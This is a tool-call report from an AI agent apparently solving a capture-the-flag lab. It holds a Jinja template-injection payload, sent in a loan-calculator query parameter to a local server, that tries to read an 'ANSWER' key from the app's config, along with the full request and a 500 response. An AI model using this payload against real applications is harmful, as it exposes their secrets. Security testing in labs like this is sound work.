# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: config_answer_key_dynamic_form
- **Call ID**: 3JDO45aYqpO8XLMYiiy0ZwevLgd

## Parameters

Parameter generation took **18.62s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "config_answer_key_dynamic_format",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(('%(' ~ 'ANSWER' ~ ')s') % config)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no"
  },
  "call_expectations": "~5s; 400 'not a number' means ANSWER key exists in config with non-numeric value (potential flag); 500 means KeyError (ANSWER not in config); 200 with numeric value means ANSWER exists but is numeric"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(('%(' ~ 'ANSWER' ~ ')s') % config)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (374 bytes):
GET /total_loan_payments?principal=%7B%25print%28%28%27%25%28%27+~+%27ANSWER%27+~+%27%29s%27%29+%25+config%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 426ns, connect: 314.857µs, server: 8.006303ms, total: 9.181553ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-2848441732.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 05:46:40 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
